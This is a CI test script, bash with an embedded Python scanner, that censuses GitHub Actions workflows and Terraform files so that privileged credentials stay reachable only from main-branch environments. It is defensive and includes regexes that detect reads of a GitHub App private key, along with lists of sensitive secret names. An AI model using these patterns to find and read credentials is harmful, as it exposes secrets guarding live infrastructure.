#!/usr/bin/env bash
#
# (#8209 Guard 1/2/4, ADR-241) The Tier-B privileged-credential census.
#
# PROPERTY. A credential that writes infrastructure, reads another tier's secrets, or reaches a
# third-party installation is reachable ONLY from `main`. The boundary is a GitHub environment
# secret on an environment whose deployment-branch policy is `main` only (ADR-241 D2), so the
# property decomposes into four things a static census can settle on every PR:
#
#   Guard 1  every job that can hold a Tier-B credential declares an `environment:`, every arm of
#            that declaration is in `tier_b_environments`, and every one of those environments has
#            a Terraform-declared `github_repository_environment_deployment_policy` with
#            `branch_pattern = "main"`. Plus AC3 (no `-c prd_terraform` read of a Tier-B name
#            outside the loader) and AC7b (the state-bucket writers are Tier B, their backend
#            credentials come from `TF_STATE_AWS_*` first, and every local `.sh` state-writer
#            sources its ambient `AWS_*` pair from a Tier-B name too — limb 3, G1k, #10990).
#   Guard 2  every `doppler run` reachable from a Tier-B job carries `--preserve-env` when it
#            reads a branch-writable config or must preserve loader-exported pins, so a value
#            the loader exported is never replaced by a same-named value from a Tier-A-writable
#            Doppler config (ADR-241 D6). `DOPPLER_TOKEN_WRITE` has read/write on `prd_terraform`
#            until operator step O11, so until then a branch actor can still plant a value there;
#            `--preserve-env` makes a planted value inert BY CONSTRUCTION rather than by trusting
#            that nobody plants one. The single carved-out invocation is the generic bulk-read
#            mode inside scripts/lib/doppler-read.sh: it exists to inject the canonical root
#            config (soleur/prd in practice), where a stale caller value must NOT win, and its
#            direct behavioral suite pins the no-preserve contract.
#   Guard 4  THE HIGHEST-SEVERITY GUARD IN THIS FILE. Every `removed { from = … }` block in
#            `apps/web-platform/infra/*.tf`, `.../git-data-root-key/*.tf` and `.../lb-staging/*.tf`
#            (the three GUARD4_ROOTS) carries `lifecycle { destroy = false }` and is reached by the apply that owns its
#            root. `doppler_secret.github_app_id` and `doppler_secret.github_app_private_key` pin
#            `config = "prd"` — they are the soleur-ai App's LIVE RUNTIME IDENTITY, the key the web
#            app mints every connected user's installation token from, not a Terraform bookkeeping
#            copy. A `removed` block that destroys instead of forgetting is not a failed apply: it
#            is EVERY CONNECTED USER DISCONNECTED. Three ways to get there, and this file has a row
#            for each: a misspelled `from` address (Terraform then plans a plain DESTROY of the
#            orphan, because no `removed` block claims it); the right address with no `-target=`
#            line (the forget is never planned, the resource stays managed with no HCL, and the
#            next untargeted apply destroys it); and `lifecycle { destroy = false }` omitted, which
#            turns the forget into a delete outright.
#
# WHY ONE SUITE OVER EVERY WORKFLOW. The census is keyed on what a job REFERENCES, never on a
# hand-kept list of jobs, so a new Tier-B job cannot escape the rule by omission. Assembly is
# every file matched by `git ls-files '.github/workflows/*.yml' '.github/workflows/*.yaml'
# '.github/actions/**/action.yml'`, with totality checked against `git ls-files` (the walk is the
# filesystem, so an UNTRACKED new workflow is censused too — fail closed), plus every `*.tf` under
# `apps/*/infra` and `infra/` for the environment and backend models, plus every `*.sh` under the
# repo root for the local state-writer limb (AC7b limb 3 — the same filesystem-walk convention).
#
# WHAT IS NOT HERE, and why. The `terraform state list` limb of AC2c is an O0 operator
# precondition, not a CI gate: CI holds no state credential at PR time. It runs here only when
# IPT_STATE_LIST names a pasted list, and the fixture rows below prove the limb works. The
# `--preserve-env` SENTINEL row (Guard 2 row 5) belongs to
# `.github/actions/infra-credentials/infra-credentials.test.sh` (AC4), which runs the real Doppler
# CLI; a static census cannot observe an environment override. Guard 3 is
# `tests/scripts/test-git-data-root-token-census.sh`. Guard 5 -- the `plan_only` shape guard --
# is rows G5a/G5b/G5c below, with fixture `replace.yml` and mutants g5-a/g5-b/g5-c. (This line
# previously CLAIMED Guard 5 existed while nothing implemented it; it was the only hit in the
# whole repo for `plan_only` outside .yml and knowledge-base/.)
#
# Harness conventions (plan › Guard Contract; ADR-193): the instrument self-test drives both
# helpers once each; mutation rows copy a PRISTINE fixture, assert the edit LANDED (md5 change
# plus an exact diff-line count), then require the NAMED census row RED; floors and the self-tests
# report with printf + exit, never through the helpers they backstop.
#
# WHY THE MUTATION MATRIX RUNS ON A SYNTHETIC FIXTURE rather than on a copy of the live tree. A
# mutant is only evidence when its named row was GREEN before the edit. The live tree is mid-
# migration — the workflow limb of #8209 lands after this guard, which is the point of writing the
# guard first (plan Phase 1 item 2: "It must go red … that red output is the inventory") — so a
# row that is already red on the live tree would score every mutant KILLED for the wrong reason.
# The fixture is the smallest fully-COMPLIANT tree the contract admits, its control run is
# asserted all-green, and every mutation is applied to a copy of it.
#
# Seams: IPT_GITHUB_DIR (the workflow/action input tree; default <repo>/.github), IPT_REPO_ROOT
# (the tree the `*.tf` model and `bash <repo-path>` resolution read; default <repo>),
# IPT_STATE_LIST (an operator-pasted `terraform state list`; default unset), IPT_BASE_REF (the
# ref whose `*.tf` are the base for the deleted-resource-block row; default the merge-base of
# HEAD and refs/remotes/origin/main — the tree the diff under test actually diverged from —
# falling back to the refs/remotes/origin/main tip when no merge base resolves).
#
# Run: bash tests/scripts/test-infra-privileged-tier-census.sh

set -uo pipefail
export TMPDIR="${TMPDIR:-/var/tmp}"

DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
ROOT="$(cd "$DIR/../.." && pwd)"
GHDIR="${IPT_GITHUB_DIR:-$ROOT/.github}"
REPODIR="${IPT_REPO_ROOT:-$ROOT}"
STATE_LIST="${IPT_STATE_LIST:-}"

# resolve_base_ref <repodir> — the ref whose `*.tf` are the G4c base. `IPT_BASE_REF` verbatim;
# else `git merge-base HEAD refs/remotes/origin/main` — the tree the diff under test actually
# diverged from, so a resource block added on main after the fork point is not attributed to
# the diff as a deletion (#9956: the tip diff reported the six egress blocks #9529 ADDED on
# main as orphans on a stale `pull/N/merge` checkout); else the refs/remotes/origin/main tip,
# the pre-#9956 semantics, when no merge base resolves (no origin/main, shallow clone, orphan
# branch). The `env -u` scrub is the repo convention for git calls in hook-reachable code
# (scripts/test-all.sh › _aff_rd_diff) — an inherited GIT_DIR/GIT_INDEX_FILE overrides `git -C`
# and would resolve the merge-base against the caller's repository.
# The resolution contract: `IPT_BASE_REF` verbatim; else `git merge-base HEAD
# refs/remotes/origin/main`; else the refs/remotes/origin/main tip. Prints the chosen ref on
# stdout and names the arm on stderr via IPT_G4C_BASE_ARM=<override|merge-base|fallback> — the
# silent-fallback arm silently restored the #9956 false-red class, so it must be observable.
# `assert_fixture_dir` is defined below and resolved at call time.
resolve_base_ref() {
  local _mb="" _rs
  # `git -C ""` widens to the CALLER's repository — an empty operand here would resolve the
  # merge-base against the wrong repo and materialize a plausible-looking base from it.
  assert_fixture_dir "${1-}"
  if [ -n "${IPT_BASE_REF:-}" ]; then
    # The ref string is scrubbed before hitting a log line — it is operator-controlled and
    # could otherwise splice a forged `FAIL <row>` into the merged suite stream a sibling
    # suite greps. [[:cntrl:]] is load-bearing: $'\x00' cannot embed a NUL in a bash word, so
    # a $'\x00-\x1f\x7f' class expands empty and scrubs nothing (measured).
    _rs="${IPT_BASE_REF//[[:cntrl:]$'\u2028\u2029']/?}"
    printf 'IPT_G4C_BASE_ARM=override ref=%s\n' "$_rs" >&2
    printf '%s' "$IPT_BASE_REF"
    return 0
  fi
  # The full ref name: a `refs/heads/origin/main` or tag can shadow the remote-tracking ref in
  # the DWIM order and rebind every operand below to a different commit. merge-base without
  # --all prints ONE best common ancestor; on criss-cross histories a different best exists —
  # accepted residual (a linear PR history is the norm in this repo).
  _mb="$(env -u GIT_DIR -u GIT_WORK_TREE -u GIT_INDEX_FILE \
    git -C "$1" merge-base HEAD refs/remotes/origin/main 2>/dev/null)" || _mb=""
  if [ -n "$_mb" ]; then
    printf 'IPT_G4C_BASE_ARM=merge-base ref=%s\n' "$_mb" >&2
    printf '%s' "$_mb"
  else
    # Tip fallback restores pre-#9956 semantics — the failure direction is a false RED on
    # post-fork main-side additions, never a hidden green, and the marker makes it visible.
    printf 'IPT_G4C_BASE_ARM=fallback ref=refs/remotes/origin/main\n' >&2
    printf '%s' "refs/remotes/origin/main"
  fi
}

passes=0; fails=0; MUTANTS_RUN=0
FAILURES=()
pass() { passes=$((passes + 1)); printf '  ok   %s\n' "$1"; }
fail() { FAILURES+=("$1"); fails=$((fails + 1)); printf '  FAIL %s\n       %s\n' "$1" "${2:-}"; }

# Instrument self-test (ADR-193): both helpers must move their counters, or nothing below is
# evidence of anything. Declared AFTER the helpers and BEFORE the first real row.
_st="$( (pass x >/dev/null; fail y >/dev/null; printf '%s %s %s' "$passes" "$fails" "${#FAILURES[@]}") )"
if [ "$_st" != "1 1 1" ]; then
  printf 'FAIL INSTRUMENT: pass()/fail() self-test read "%s", expected "1 1 1"\n' "$_st" >&2; exit 1
fi

for d in "$GHDIR/workflows" "$GHDIR/actions"; do
  [ -d "$d" ] || { printf 'FAIL SETUP: %s not found\n' "$d" >&2; exit 1; }
done
python3 -c 'import yaml' 2>/dev/null || { printf 'FAIL SETUP: python3 yaml module unavailable\n' >&2; exit 1; }

# Canonical copy of plugins/soleur/test/test-helpers.sh's guard (the fixture-dir-operand-assert
# suite pins every tracked copy byte-identical). Executed as a statement before writes under a
# caller-supplied root so the P1b relative-operand ratchet can see the operand is absolute.
assert_fixture_dir() {
  case "${1-}" in
    "") printf 'FATAL: fixture dir is EMPTY; git -C "" would operate on %s\n' "$PWD" >&2; exit 2 ;;
    */../*|*/..) printf 'FATAL: fixture dir %s contains ..; refusing\n' "$1" >&2; exit 2 ;;
    /proc/*|/sys/*|/dev/*) printf 'FATAL: fixture dir %s is a synthetic-fs path; refusing\n' "$1" >&2; exit 2 ;;
    /|//|/.) printf 'FATAL: fixture dir resolves to the filesystem root; refusing\n' >&2; exit 2 ;;
    /*) : ;;
    *)  printf 'FATAL: fixture dir %s is RELATIVE; refusing\n' "$1" >&2; exit 2 ;;
  esac
}

# (#9956) THE FIXTURE GIT ENVIRONMENT, sourced BEFORE any fixture is created. The G4c base legs
# below build this suite's first `git init` fixture (a synthetic repo exercising the production
# resolve_base_ref/materialize_base_dir path), so this file MUST go through the #7849 chokepoint:
# sourcing it ARMS the tripwire that refuses an inherited GIT_DIR — in a linked worktree git
# exports GIT_DIR/GIT_INDEX_FILE to every hook as absolute paths, and they override `git -C`, so
# an un-scrubbed `git init` would initialise nothing and its commits would land on the caller's
# live branch (#7833). `git_fixture_env` then exports the ceiling ($T's parent), a synthesized
# identity, and config hermeticity into THIS shell, so every `git -C` fixture call is contained.
# The suite's own `git -C "$REPODIR"` reads are unaffected: REPODIR is itself the repo root, so
# discovery finds its .git without ever climbing to the ceiling.
# shellcheck source=../../plugins/soleur/test/lib/git-fixture-env.sh
source "${ROOT}/plugins/soleur/test/lib/git-fixture-env.sh" \
  || { printf 'FAIL SETUP: could not source the fixture git environment\n' >&2; exit 1; }

T="$(mktemp -d "${TMPDIR}/infra-privileged-tier-census.XXXXXX")" || { printf 'FAIL SETUP: mktemp\n' >&2; exit 1; }
_REACHED_VERDICT=""; _rc=0
trap '_rc=$?; rm -rf "$T"; if [ "$_rc" -eq 0 ] && [ -z "$_REACHED_VERDICT" ]; then printf "FAIL: suite exited 0 before its verdict\n" >&2; exit 1; fi' EXIT
assert_fixture_dir "$T"
git_fixture_env "$T" || { printf 'FAIL SETUP: git_fixture_env refused the fixture root %s\n' "$T" >&2; exit 1; }
mkdir -p "$T/mut" || { printf 'FAIL SETUP: mkdir %s/mut\n' "$T" >&2; exit 1; }

printf '\n=== infra-privileged tier census (Guards 1, 2 and 4; #8209, ADR-241) ===\n\n'

cat > "$T/ipt.py" <<'PY'
import sys, os, re, json, yaml, subprocess, glob, posixpath, tempfile

GHDIR, REPO = sys.argv[1], sys.argv[2]
STATE_LIST = sys.argv[3] if len(sys.argv) > 3 and sys.argv[3] else ""
BASE_ROOT = sys.argv[4] if len(sys.argv) > 4 and sys.argv[4] else ""
CHECK_GIT = (os.path.abspath(GHDIR) == os.path.abspath(os.path.join(REPO, ".github"))
             and os.path.exists(os.path.join(REPO, ".git")))

# ── constants (plan Phase 1 item 1) ────────────────────────────────────────────────
ENV_SECRETS = ["DOPPLER_TOKEN_INFRA_PRIVILEGED", "DOPPLER_TOKEN_WRITE", "DOPPLER_TOKEN_GIT_DATA_ROOT", "DOPPLER_TOKEN_INFRA_APP",
               # #9927 D2-2 / #12158 — the inngest write-path replacement. ENVIRONMENT-scoped on
               # `inngest-cutover` (main-only + required-reviewer), so any job naming it is Tier-B
               # classified and must declare a Tier-B `environment:` (the G1b/G1c rows).
               "DOPPLER_TOKEN_INNGEST_CUTOVER_WRITE", "DOPPLER_TOKEN_DEPLOY_CHANNEL",
               # #13623-B -- the R2 read token for soleur-r2-account-tokens/prd, an environment secret on
               # `infra-privileged`. G8e pins WHO names it; this membership makes G1b/G1c force a literal
               # Tier-B environment on any job that does.
               "DOPPLER_TOKEN_R2_ACCOUNT_TOKENS",
               # #10582 G1b -- the SSH bridge read token for soleur-ssh-bridge/prd, an environment secret on
               # `ssh-bridge`, `infra-privileged`, `web-platform-infra-apply`, and `workspaces-luks-cutover`.
               # Membership makes G1b/G1c force a Tier-B environment on any job that names it.
               "DOPPLER_TOKEN_SSH_BRIDGE"]
# #9294 PR-B — the deploy-channel family. Tier-B membership is what makes G1g's
# no-non-loader-read row apply to the trio: a `doppler secrets get <trio>` with
# `-c prd_terraform` (or a prd_terraform DOPPLER_CONFIG env) outside the loader
# is RED. The job-level environment boundary is G1l. Split literals: this file's
# own embedded scanner machinery already carries counted invocation shapes, so a
# contiguous literal trio stem would key census rows here. Name-keyed rather than
# positional: appending another Tier-B name must never change which names G1l owns.
DEPLOY_CHANNEL_TRIO_NAMES = ["WEBHOOK_" + "DEPLOY_SECRET", "CF_ACCESS_" + "CLIENT_ID", "CF_ACCESS_" + "CLIENT_SECRET"]
# #10582 G1b PR-B — the SSH bridge trio family. Tier-B membership enforces G1g (both workflow steps
# and composite actions) and G1l (literal Tier-B environment on every naming job). Split literals so
# this census file never holds contiguous literal trio stems.
SSH_BRIDGE_TRIO_NAMES = ["CI_SSH_ACCESS_" + "TOKEN_ID", "CI_SSH_ACCESS_" + "TOKEN_SECRET", "DEPLOY_SSH_" + "PRIVATE_KEY"]
TIER_B_NAMES = ["DOPPLER_TOKEN_TF", "HCLOUD_TOKEN", "CF_API_TOKEN_R2", "CF_API_TOKEN_R2_SOLEUR",
                "GITHUB_INFRA_APP_ID", "GITHUB_INFRA_APP_INSTALLATION_ID", "GITHUB_INFRA_APP_PRIVATE_KEY",
                "TF_STATE_AWS_ACCESS_KEY_ID", "TF_STATE_AWS_SECRET_ACCESS_KEY",
                "GIT_DATA_ROOT_STATE_AWS_ACCESS_KEY_ID", "GIT_DATA_ROOT_STATE_AWS_SECRET_ACCESS_KEY",
                *DEPLOY_CHANNEL_TRIO_NAMES, *SSH_BRIDGE_TRIO_NAMES]
TIER_B_ENVIRONMENTS = {"infra-privileged", "web-platform-infra-apply", "inngest-cutover", "workspaces-luks-cutover", "deploy-channel", "ssh-bridge"}
PRIV_STATE_BUCKET = "soleur-terraform-state"
PR_READABLE_STATE_BUCKET = "soleur-terraform-state-pr-readable"
STATE_WRITE_BUCKETS = {PRIV_STATE_BUCKET, PR_READABLE_STATE_BUCKET}
LOADER_REL = os.path.join("actions", "infra-credentials", "action.yml")
GUARD4_ROOTS = ["apps/web-platform/infra", "apps/web-platform/infra/git-data-root-key", "apps/web-platform/infra/lb-staging"]

out = []
def check(name, cond, detail=""):
    out.append("%s\t%s\t%s" % ("ok" if cond else "FAIL", name,
                               str(detail)[:400].replace("\t", " ").replace("\n", " ")))

DOPPLER_RUN = re.compile(r"doppler\s+run\b")
# COMMAND POSITION. `doppler run` and `doppler secrets get` appear in this repo's workflows far
# more often inside COMMENTS and inside `::error::` prose than as commands — "without this read the
# `doppler run` wrapper fail-closes" is a sentence, not an invocation. A census anchored on the bare
# token scores every one of those, so the anchor is SYNTACTIC: the token must sit where a command
# can start (line start, or after `|`, `;`, `&&`, `||`, `(`, `$(`, `{`, `!`, `then`, `do`, `else`,
# optionally behind VAR=value prefixes and one `timeout N[smhd]` prefix, #12742 R3), on a line that is not a shell comment.
# Guard 2's `doppler run` census does not rely on this list: it counts every hit in shell code (in_code), see invocations().
CMD_POS = re.compile(r"(?:^|[|;&({!]|\$\(|&&|\|\||\bthen\b|\bdo\b|\belse\b)\s*"
                     r"(?:[A-Za-z_][A-Za-z0-9_]*=[^\s]*\s+)*(?:timeout\s+[0-9]+[smhd]?\s+)?$")

HEREDOC_OPEN = re.compile(r"<<-?\s*[\"\']?([A-Za-z_][A-Za-z0-9_]*)[\"\']?")

# The line's first command token is echo/printf, so its arguments are data.
PRINTS = re.compile(r"(?:echo|printf)\b")

def in_quotes(line, idx):
    """True when `idx` falls inside a single- or double-quoted span of `line`.

    One pass with two flags, which is what a shell does. A backslash escape consumes the
    next character so a `\\"` inside a double-quoted string does not close it -- the
    workflows use that form in nearly every `::error::` body.
    """
    sq = dq = False
    i = 0
    while i < idx and i < len(line):
        c = line[i]
        if c == "\\":
            i += 2
            continue
        if c == "'" and not dq:
            sq = not sq
        elif c == '"' and not sq:
            dq = not dq
        i += 1
    return sq or dq

def in_code(line, idx):
    """True when `idx` is in shell CODE: outside every quoted span, or inside a `$( )` command
    substitution (which re-opens code even inside double quotes: `OUT="$(doppler run ...)"`).
    A stack scanner, unlike in_quotes, because the substitution nests."""
    st = ["c"]
    i = 0
    while i < idx and i < len(line):
        c, top = line[i], st[-1]
        if c == "\\" and top != "s":
            i += 2
            continue
        if top == "s":
            if c == "'":
                st.pop()
        elif c == "$" and line[i + 1:i + 2] == "(":
            st.append("p")
            i += 1
        elif top == "d":
            if c == '"':
                st.pop()
        elif c == "'":
            st.append("s")
        elif c == '"':
            st.append("d")
        elif c == ")" and top == "p":
            st.pop()
        i += 1
    return st[-1] in ("c", "p")

def cmd_sites(body, pat, any_pos=False):
    """(line, match) for every `pat` hit that sits in command position on a non-comment,
    non-HEREDOC line. With any_pos, a hit in shell CODE (in_code) counts whatever precedes it;
    only a hit inside a quoted string still needs CMD_POS (Guard 2's fail-closed census).

    The heredoc skip is load-bearing, not tidiness. This repo's workflows print operator
    instructions out of heredocs and `echo` bodies -- "re-run wrapped in `doppler run -p
    soleur -c prd_terraform -- ...`" -- and those lines are DATA, not invocations. Counting
    them produced findings against files whose only offence was documenting a command, and
    the remedy a reader would reach for is to edit the message, which changes what an
    operator is told to paste while fixing nothing. A shell does not execute a heredoc
    body; neither does this census.

    Only the CLOSING delimiter ends the region, matching shell semantics, and an
    unterminated heredoc swallows the rest of the body -- which is the fail-closed
    direction: a missed invocation is a FAIL this row cannot raise, never a pass it
    wrongly grants, because the enclosing guard is "no site lacks the flag".
    """
    pending = None
    for line in CONT.sub(" ", body).split("\n"):
        if pending is not None:
            if line.strip() == pending:
                pending = None
            continue
        stripped = line.lstrip()
        if stripped.startswith("#"):
            continue
        h = HEREDOC_OPEN.search(line)
        printing = PRINTS.match(stripped) is not None
        for m in pat.finditer(line):
            # A hit AFTER a `<<EOF` on the same line is already inside the body.
            if h and m.start() > h.start():
                continue
            # A hit inside the ARGUMENT of `echo`/`printf` is a string being PRINTED, not
            # a command being run. CMD_POS cannot tell the difference, because a boundary
            # token inside the quoted text (`... && doppler run ...`, or
            # `TOKEN="$(doppler secrets get ...)"`) looks exactly like a real one. This
            # repo prints operator instructions constantly, so without this the row
            # reports the workflow that DOCUMENTS a command, and the reader's natural fix
            # is to edit the message -- changing what an operator is told to paste while
            # fixing nothing.
            #
            # Scoped to echo/printf deliberately, NOT to "inside any quotes": a real
            # `sh -c 'exec doppler run ...'` IS an invocation and this repo has several
            # (systemd units, cloud-init runcmd). A blanket quote skip would blind the
            # census to exactly those.
            if printing and in_quotes(line, m.start()):
                continue
            if CMD_POS.search(line[:m.start()]) or (any_pos and in_code(line, m.start())):
                yield line, m
        if h:
            pending = h.group(1)

SEC_REF = re.compile(r"secrets\s*\.\s*(" + "|".join(ENV_SECRETS) + r")(?![A-Za-z0-9_])", re.I)
ENV_EXPR = re.compile(r"\$\{\{\s*env\.([A-Za-z_][A-Za-z0-9_]*)\s*\}\}")
CONT = re.compile(r"\\\n\s*")
# dynamic-secrets-scanner:start
# Expression-scoped non-static `secrets` allowlist (#13832): inside every GitHub Actions
# `${{ ... }}` expression (parsed with GHA single-quote `''` rules -- never `\` escapes --
# and fail-closed on unterminated `${{`) and every case-insensitive `if:` value, any
# standalone `secrets` context identifier NOT immediately followed by an ASCII-space-only
# static `.NAME` dereference reds this row. Restricting whitespace to ` *` (not `\s*`) closes
# the cross-guard `jdump` newline/tab bypass where `\n`/`\t` becomes `\\n`/`\\t` in JSON.
DYNAMIC = re.compile(
    r"(?<![A-Za-z0-9_.-])secrets(?![A-Za-z0-9_-])(?! *\. *[A-Za-z_][A-Za-z0-9_]*)",
    re.I,
)

def extract_gha_exprs(s):
    """Every `${{ ... }}` expression body in `s`, respecting GHA single-quoted strings
    (where ONLY `''` escapes a quote, never `\\`). Fail-closed: an unterminated `${{`
    extends to end-of-string so nothing hides behind it."""
    exprs = []
    i, n = 0, len(s)
    while i < n:
        j = s.find("${{", i)
        if j < 0:
            break
        k = j + 3
        in_sq = False
        while k < n:
            c = s[k]
            if in_sq:
                if c == "'":
                    if k + 1 < n and s[k + 1] == "'":
                        k += 2
                        continue
                    in_sq = False
                k += 1
            else:
                if c == "'":
                    in_sq = True
                    k += 1
                elif c == "}" and k + 1 < n and s[k + 1] == "}":
                    exprs.append(s[j + 3:k])
                    k += 2
                    break
                else:
                    k += 1
        else:
            exprs.append(s[j + 3:])
        i = k
    return exprs

def has_dynamic_secrets(node, key=None):
    """True if any YAML string key or value in `node` contains a non-static `secrets`
    reference inside a `${{ ... }}` expression or a case-insensitive `if:` value."""
    if isinstance(node, dict):
        for k, v in node.items():
            if isinstance(k, str) and any(DYNAMIC.search(e) for e in extract_gha_exprs(k)):
                return True
            if has_dynamic_secrets(v, k if isinstance(k, str) else None):
                return True
        return False
    if isinstance(node, list):
        return any(has_dynamic_secrets(v, None) for v in node)
    if isinstance(node, str):
        if isinstance(key, str) and key.lower() == "if":
            return bool(DYNAMIC.search(node))
        return any(DYNAMIC.search(e) for e in extract_gha_exprs(node))
    return False
# dynamic-secrets-scanner:end

def jdump(v):
    return json.dumps(v, default=str)

# ── 1. the input tree ──────────────────────────────────────────────────────────────
files = []
for sub in ("workflows", "actions"):
    for dp, _dn, fn in os.walk(os.path.join(GHDIR, sub)):
        for f in fn:
            if f.lower().endswith((".yml", ".yaml")):
                files.append(os.path.join(dp, f))
files.sort()
tracked = []
if CHECK_GIT:
    r = subprocess.run(["git", "-C", REPO, "ls-files",
                        ".github/workflows/*.yml", ".github/workflows/*.yaml",
                        ".github/actions/**/action.yml"], capture_output=True, text=True)
    tracked = [l for l in r.stdout.split() if l]
seen = {os.path.realpath(p) for p in files}
missing = [t for t in tracked if os.path.realpath(os.path.join(REPO, t)) not in seen]
# The read, and the refusal. Both are matched in COMMAND POSITION via cmd_sites, so neither
# is satisfiable by a comment, a heredoc body or an `echo` argument.
# Global flags before `secrets`, flags before the name, and a quoted name are all the same
# read (#9360 review): `doppler -p soleur secrets get --plain "GITHUB_APP_PRIVATE_KEY"`. The
# argument runs stop at a shell separator, so a later command on the line is not absorbed.
APP_PEM_READ = re.compile(r"doppler\s+(?:[^\s;|&)]+\s+)*?secrets\s+get\s+(?:[^\s;|&)]+\s+)*?[\"']?((?:CUSTOMER_)?GITHUB_APP_PRIVATE_KEY)\b")
# Anchored on the `if`, not on the `[[`: cmd_sites tests what precedes the MATCH START for a
# command boundary, and a bare `[[` is preceded by `if ` -- which is a keyword, not a boundary
# token, so the match was rejected at all four live sites. Starting at `if` puts the match at
# line start, where the boundary is unambiguous.
SENTINEL_TEST = re.compile(r'if\s+\[\[\s*"\$PEM"\s*==\s*EVICTED_SEE_ADR_241\s*\]\]')

def step_sites(doc):
    """(job, run body) for every `run:` step in a workflow OR a composite action.

    `job` is `(name, body)` for a workflow step and None for a composite step. Composite
    actions keep their steps under `runs.steps`, not `jobs.*.steps` -- the job model above
    iterates `doc["jobs"]` and therefore contributes ZERO steps for them, so a row built on
    that model would silently exempt `.github/actions/**`.
    """
    if not isinstance(doc, dict):
        return
    for jn, j in (doc.get("jobs") or {}).items():
        if isinstance(j, dict):
            for st in (j.get("steps") or []):
                if isinstance(st, dict) and st.get("run"):
                    yield (jn, j), str(st["run"])
    runs = doc.get("runs")
    if isinstance(runs, dict):
        for st in (runs.get("steps") or []):
            if isinstance(st, dict) and st.get("run"):
                yield None, str(st["run"])

def step_bodies(doc):
    """Every `run:` body in a workflow OR a composite action (step_sites without the job)."""
    for _job, body in step_sites(doc):
        yield body

check("G1a: the census scanned the workflow/composite-action set (%d files scanned, %d tracked)"
      % (len(files), len(tracked)), len(files) >= 1 and not missing,
      "files=%d tracked=%d missing=%s" % (len(files), len(tracked), missing[:5]))
print("IPT_FILES_SCANNED=%d" % len(files), file=sys.stderr)

docs, parse_err = {}, []
for p in files:
    rel = os.path.relpath(p, GHDIR)
    text = open(p, encoding="utf-8", errors="replace").read()
    try:
        doc = yaml.safe_load(text)
    except Exception:
        parse_err.append(rel); continue
    docs[rel] = (doc if isinstance(doc, dict) else {}, text)

# RAW scalars for opt-in values and expression walking (#13199 P3 review, #13832): yaml.safe_load
# turns `yes`/`on`/`True` into a bool, which the walker used to read back as "true" -- green for a
# value the loader refuses. This loader drops ONLY the bool resolver, so every unquoted scalar stays
# the string Actions passes on.
class _G8StrLoader(yaml.SafeLoader):
    pass
def _g8_construct_mapping(loader, node, deep=False):
    seen = set()
    for key_node, _ in node.value:
        k = loader.construct_object(key_node, deep=deep)
        if k in seen:
            raise yaml.constructor.ConstructorError(
                "while constructing a mapping", node.start_mark,
                "found duplicate key %r" % (k,), key_node.start_mark)
        seen.add(k)
    return loader.construct_mapping(node, deep=deep)
_G8StrLoader.add_constructor(yaml.resolver.BaseResolver.DEFAULT_MAPPING_TAG, _g8_construct_mapping)
_G8StrLoader.yaml_implicit_resolvers = {
    ch: [(tag, rx) for tag, rx in rs if tag != "tag:yaml.org,2002:bool"]
    for ch, rs in yaml.SafeLoader.yaml_implicit_resolvers.items()}
_g8_raw = {}
def raw_doc(rel, text):
    """The _G8StrLoader parse of one docs entry, parsed ONCE and shared by G1e, raw_steps, G8e and G8h
    (perf P3: G8e used to re-parse all ~120 docs, ~5.8s CPU per run). G1e eagerly warms _g8_raw for
    every docs entry ahead of G4e/G8e/G8h. Records parse exceptions and non-dict non-None YAML roots
    into parse_err so callers never treat a malformed or non-mapping file as an empty compliant dict."""
    if rel not in _g8_raw:
        try:
            d = yaml.load(text, Loader=_G8StrLoader)
        except Exception:
            if rel not in parse_err:
                parse_err.append(rel)
            d = None
        if d is not None and not isinstance(d, dict):
            if rel not in parse_err:
                parse_err.append(rel)
            d = None
        _g8_raw[rel] = d if isinstance(d, dict) else {}
    return _g8_raw[rel]

# ── 2. job model ───────────────────────────────────────────────────────────────────
def env_arms(raw):
    """Every value `environment:` can resolve to. Scalar, mapping form, or a ${{ }} expression."""
    if raw is None:
        return None
    if isinstance(raw, dict):
        raw = raw.get("name")
        if raw is None:
            return [""]
    s = str(raw)
    if "${{" in s:
        # (#9755) `==`/`!=` comparison operands are predicate literals, never environment names
        # the value can resolve to: `inputs.op == 'backup'` names an OP, `github.ref ==
        # 'refs/heads/main'` names a REF. The cutover job's environment ternary carries one such
        # comparison per gated op; reading them as arms would red G1c/G1j on 'arm', 'backup', ...
        # which are not environments. Strip each comparison's quoted operand on either side
        # before collecting RESULT literals — a result literal (the `&&`/`||` side) is still an
        # arm, which is what g1-2 pins.
        s = re.sub(r"'[^']*'\s*(?:==|!=)", "", s)
        s = re.sub(r'"[^"]*"\s*(?:==|!=)', "", s)
        s = re.sub(r"(?:==|!=)\s*'[^']*'", "", s)
        s = re.sub(r'(?:==|!=)\s*"[^"]*"', "", s)
        # The `|| ''` / `|| ""` false arm needs no extra collection: the findall below already
        # captures the empty quoted literal (the earlier `\|\|\s*''` append only duplicated it).
        # Residual blind spots, named with the direction EACH fails — an earlier version of
        # this comment claimed all of them fail LOUD, and it was wrong in both directions:
        #   * a FUNCTION predicate keeps its argument literal as a collected arm — and when
        #     that literal is IN the set it fails GREEN: `contains(x, 'inngest-cutover')` reads
        #     as an in-set arm while binding nothing as an environment name (only an
        #     out-of-set function literal still reds G1c — the in-set case blinds);
        #   * `cond && 'env'` with NO `||` arm yields a single in-set literal and fails GREEN
        #     the same way, even though a falsy `cond` resolves to NO environment on that
        #     dispatch — an unbound dispatch the `''`-arm clauses below cannot see either;
        #   * `'a' == 'b'` strips 'a' but leaves 'b' collectible — that one DOES surface as a
        #     NON-TIER-B arm, never a missed gate.
        arms = re.findall(r"'([^']*)'", s) + re.findall(r'"([^"]*)"', s)
        # An expression yielding NO quoted literal is UNPARSEABLE, not an empty arm: the `[""]`
        # fallback used to land here, and G1c's `''` exemption would read a fully-dynamic or
        # literal-free `environment:` GREEN where the pre-#9755 code went red. The sentinel is
        # outside TIER_B_ENVIRONMENTS, so it stays red wherever arms are membership-checked —
        # G1c owns the red, and G1h/G1j/G6a refuse it through their own `all(a in
        # TIER_B_ENVIRONMENTS)` gates (G1d deliberately EXCLUDES it from the declared set —
        # demanding a deployment policy for a sentinel would only duplicate the red);
        # arms_maybe_tier_b maps it onto `''`, the refusing direction for ITS ban.
        return arms if arms else ["__UNPARSEABLE__"]
    return [s]

class Job(object):
    pass

def wf_triggers(doc):
    """A workflow's trigger NAMES, from every `on:` form (case-insensitive key lookup, incl. quoted "On":):
    a scalar, a list or a mapping (#13054 review; #14331 PR C fix round 2)."""
    on = None
    if isinstance(doc, dict):
        if "on" in doc:
            on = doc["on"]
        elif True in doc:
            on = doc[True]
        else:
